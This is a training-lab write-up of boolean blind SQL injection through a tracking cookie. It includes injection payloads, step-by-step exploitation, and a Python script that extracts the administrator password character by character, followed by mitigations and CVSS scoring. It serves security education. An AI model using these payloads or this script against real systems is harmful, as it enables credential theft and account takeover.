# Title: Boolean Blind SQL Injection via Conditional Responses

# **Description**

The application sets a `TrackingId` cookie whose value is embedded directly into a SQL query with no parameterization. Unlike error-based injection, the server returns no database errors — it only produces two distinct application-level states:

- The string `"Welcome back!"` appears in the HTML when the query returns at least one row (TRUE condition).
- The string is absent when the query returns no rows (FALSE condition).

This binary signal is sufficient to extract arbitrary data from the database one bit at a time. By injecting a boolean `AND` clause that evaluates a single-character substring of the target value, and observing whether "Welcome back!" appears, an attacker can determine each character of the password through a series of true/false questions.

Injected query skeleton:

```sql
SELECT * FROM tracking WHERE id = 'xyz'
AND (SELECT SUBSTRING(password, {index}, 1) FROM users WHERE username='administrator') = '{char}'--'
```

If the guessed character at position `{index}` matches, the condition is TRUE and "Welcome back!" is rendered. This is automated per-character across the full password length using a script.

# **Steps to Exploit**

1. Intercept a request to the home page in Burp Suite. Identify that a valid `TrackingId` returns `"Welcome back!"` in the HTML response.
2. Append `' AND 1=1--` to the cookie value. Verify "Welcome back!" still appears (TRUE — query still returns a row).
3. Append `' AND 1=2--` to the cookie value. Verify "Welcome back!" disappears (FALSE — confirming injectable conditional logic).
4. Determine the password length first (optional) by injecting:
   ```
   ' AND (SELECT 'x' FROM users WHERE username='administrator' AND LENGTH(password)>1)='x'--
   ```
5. Run the Python extraction script below, brute-forcing each character position against the known charset, using the presence of "Welcome back!" as the oracle.
6. Log in to the application with the extracted credentials.

# **Proof of Concept**

**Base payload structure (single character oracle):**

```
TrackingId=xyz' AND (SELECT SUBSTRING(password,{index},1) FROM users WHERE username='administrator')='{char}'--
```

**Python Extraction Script:**

```python
import requests
import string

url = "https://YOUR-LAB-ID.web-security-academy.net/"
session_cookie = "YOUR_SESSION_COOKIE"
tracking_id = "xyz"
charset = string.ascii_lowercase + string.digits

password = ""

for i in range(1, 21):  # adjust range to password length
    for char in charset:
        payload = (
            f"{tracking_id}' AND "
            f"(SELECT SUBSTRING(password,{i},1) FROM users "
            f"WHERE username='administrator')='{char}'--"
        )
        cookies = {"TrackingId": payload, "session": session_cookie}
        r = requests.get(url, cookies=cookies, verify=False)
        if "Welcome back!" in r.text:
            password += char
            print(f"[+] Position {i}: {char}  →  password so far: {password}")
            break

print(f"\n[*] Extracted password: {password}")
```

Each iteration sends one HTTP request. For a 20-character password over a 36-character charset, this requires at most 720 requests.

**Screenshot – Terminal output showing the Python script extracting the password character by character:**

![Python script output with extracted password](<images/Blind SQL injection with conditional responses.png>)

# **Impact**

- Full extraction of the administrator's password without any error message or data leak in HTTP responses.
- Account takeover once the password is used to authenticate.
- Technique scales to enumerate all tables, columns, and data visible to the database user — not just passwords.
- Undetectable by standard error-page monitoring since the server always returns HTTP 200.
- Demonstrates that even minimal information leakage (a single bit per response) is sufficient for complete data exfiltration.

# **Mitigation / Remediation**

1. Use **parameterized queries** (prepared statements) for all SQL interactions — this is the only reliable fix.
2. Do not expose application-state indicators (e.g., "Welcome back!") that are directly tied to raw SQL query results.
3. Implement consistent, generic responses for all query outcomes to prevent boolean-based oracle construction.
4. Apply strict input validation on the `TrackingId` cookie — enforce a fixed-length alphanumeric format and reject deviations.
5. Use a WAF rule to detect SQL keywords (`SUBSTRING`, `SELECT`, `AND`) in cookie values as an additional defense layer.
6. Apply the principle of least privilege: the tracking query's database account must not have `SELECT` access to the `users` table.

# **CVSS Score**

CVSS v3.1 Score: **7.5 (High)**
Vector: `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N`

# **CVSS Justification**

| Metric | Value | Reasoning |
|---|---|---|
| Attack Vector | Network | Exploitable remotely via a modified cookie in any HTTP request |
| Attack Complexity | Low | The oracle is consistent and deterministic; automation is straightforward |
| Privileges Required | None | The `TrackingId` cookie is assigned to all visitors, including unauthenticated ones |
| User Interaction | None | Fully attacker-driven; the victim's browser is not involved |
| Scope | Unchanged | Impact is limited to the application's own database |
| Confidentiality | High | Full administrator credentials extracted; all database data reachable by the DB user is at risk |
| Integrity | None | Read-only exfiltration — no data was modified |
| Availability | None | Application remains fully operational throughout the attack |
